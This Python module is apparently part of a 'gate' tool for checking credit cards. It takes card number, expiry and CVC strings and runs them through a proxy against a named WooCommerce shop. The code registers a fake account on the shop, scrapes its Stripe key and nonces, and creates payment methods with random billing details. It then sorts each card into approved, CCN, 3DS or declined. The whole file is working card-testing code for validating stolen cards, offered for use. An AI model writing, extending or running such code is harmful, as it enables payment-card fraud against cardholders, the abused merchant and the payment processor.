"""
stripe.py — Stripe Auth (unclesupply.com) — MONTANA-compatible.
مُنقّى من mmm/chk.py: كشف CCN، billing عشوائي، extraction متعدد.
"""
import logging
import random
import re
import uuid

import requests

from gates.stripe_shared import (
    classify_stripe_response, random_billing, extract_first,
    PK_PATTERNS, ACCT_PATTERNS, NONCE_PATTERNS,
)
from gates.luma import get_cached_bin_info

log = logging.getLogger(__name__)

LINK = "https://unclesupply.com"
UA = ("Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36")

# خريطة result_type → status (متوافقة مع app.py الحالي)
_STATUS_MAP = {
    "CHARGE":             "approved",
    "CCN":                "approved",
    "INSUFFICIENT_FUNDS": "approved",
    "EXPIRED":            "approved",
    "OTP":                "3ds",
    "INCORRECT_NUMBER":   "declined",
    "DECLINED":           "declined",
    "ERROR":              "error",
}


def _stripe_auth(link: str, ccx: str, proxy: str | None) -> dict:
    """
    Shared impl — الأربع مواقع بتعمل نفس الـ flow.
    Returns montana-compatible dict: {status, message, result_type, card_info, proxy_ip}
    """
    parts = re.split(r'[|/]', ccx.strip())
    if len(parts) < 4:
        return {"status": "declined", "message": "Invalid format",
                "result_type": "ERROR", "card_info": {}, "proxy_ip": "Direct"}

    n, mm, yy, cvc = parts[0].strip(), parts[1].strip().zfill(2), parts[2].strip(), parts[3].strip()
    if "20" in yy:
        yy = yy.split("20")[1]

    # BIN info
    try:
        bin_info = get_cached_bin_info(n)
        card_info = {
            "scheme": bin_info.get("brand", "Unknown"),
            "type": bin_info.get("type", "Unknown"),
            "country_full_name": bin_info.get("country_name", "Unknown"),
            "country_flag": bin_info.get("country_flag", "🌍"),
            "bank_name": bin_info.get("bank", "Unknown"),
            "level": bin_info.get("level", "Unknown"),
            "bin_format": bin_info.get("bin_format", f"{n[:6]} - Unknown"),
        }
    except Exception:
        card_info = {}

    proxy_display = proxy or "Direct"
    session = requests.Session()
    session.verify = False
    if proxy:
        try:
            from gates.luma import format_proxy_for_requests
            p = format_proxy_for_requests(proxy)
            if p:
                session.proxies.update(p)
        except Exception:
            pass

    def _ret(status, message, rt):
        return {"status": status, "message": message, "result_type": rt,
                "card_info": card_info, "proxy_ip": proxy_display}

    headers = {"user-agent": UA}

    # 1. Register nonce
    try:
        r = session.get(f"{link}/my-account/", headers=headers, timeout=20)
    except Exception as e:
        return _ret("error", str(e)[:80], "ERROR")

    reg_nonce = extract_first(r.text, [r'name="woocommerce-register-nonce" value="(.*?)"'])
    if not reg_nonce:
        return _ret("declined", "Page not found (site blocked?)", "ERROR")

    # 2. Register fake user
    session.post(
        f"{link}/my-account/", headers=headers, timeout=20,
        data={
            "username": f"LOSH_u_{uuid.uuid4().hex[:8]}",
            "email":    f"LOSH_{uuid.uuid4().hex[:8]}@gmail.com",
            "password": f"LOSH_P_{uuid.uuid4().hex[:8]}!",
            "woocommerce-register-nonce": reg_nonce,
            "register": "Register",
        },
    )

    # 3. Get payment page (PK, acct, nonce)
    try:
        r3 = session.get(f"{link}/my-account/add-payment-method/", headers=headers, timeout=20)
    except Exception as e:
        return _ret("error", str(e)[:80], "ERROR")

    pk = extract_first(r3.text, PK_PATTERNS)
    if not pk:
        return _ret("declined", "PK not found", "ERROR")

    acct_raw = extract_first(r3.text, ACCT_PATTERNS)
    acct = f"&_stripe_account={acct_raw}" if acct_raw else ""

    addnonce = extract_first(r3.text, NONCE_PATTERNS)
    if not addnonce:
        return _ret("declined", "Setup nonce not found", "ERROR")

    # 4. Create Stripe PM (billing عشوائي من chk.py)
    billing = random_billing()
    pm_data = (
        f"type=card&card[number]={n}&card[cvc]={cvc}"
        f"&card[exp_year]={yy}&card[exp_month]={mm}"
        f"&allow_redisplay=unspecified"
        f"&billing_details[address][postal_code]={billing['postal_code']}"
        f"&billing_details[address][country]={billing['country']}"
        f"&payment_user_agent=stripe.js%2F6c35f76878%3B+stripe-js-v3"
        f"%2F6c35f76878%3B+payment-element%3B+deferred-intent"
        f"&key={pk}{acct}"
    )
    try:
        r4 = session.post(
            "https://api.stripe.com/v1/payment_methods",
            data=pm_data, timeout=20,
            headers={
                "authority": "api.stripe.com",
                "accept": "application/json",
                "content-type": "application/x-www-form-urlencoded",
                "origin": "https://js.stripe.com",
                "referer": "https://js.stripe.com/",
                "user-agent": UA,
            },
        )
        pm_json = r4.json()
    except Exception as e:
        return _ret("error", str(e)[:80], "ERROR")

    if "id" not in pm_json:
        err = pm_json.get("error", {}).get("message", "PM creation failed")
        rt, msg = classify_stripe_response(err)
        return _ret(_STATUS_MAP.get(rt, "declined"), msg, rt)

    pm_id = pm_json["id"]

    # 5. Confirm setup intent
    try:
        r5 = session.post(
            f"{link}/wp-admin/admin-ajax.php",
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Referer": f"{link}/my-account/add-payment-method/",
                "Origin": link,
                "user-agent": UA,
            },
            data={
                "action": "wc_stripe_create_and_confirm_setup_intent",
                "wc-stripe-payment-method": pm_id,
                "wc-stripe-payment-type": "card",
                "_ajax_nonce": addnonce,
            },
            timeout=20,
        )
        text = r5.text
    except Exception as e:
        return _ret("error", str(e)[:80], "ERROR")

    # 6. Classify (التحسين الكبير: CCN detection)
    rt, msg = classify_stripe_response(text)
    return _ret(_STATUS_MAP.get(rt, "declined"), msg, rt)


def mejorstripe(ccx, proxy_str=None):
    return _stripe_auth(LINK, ccx, proxy_str)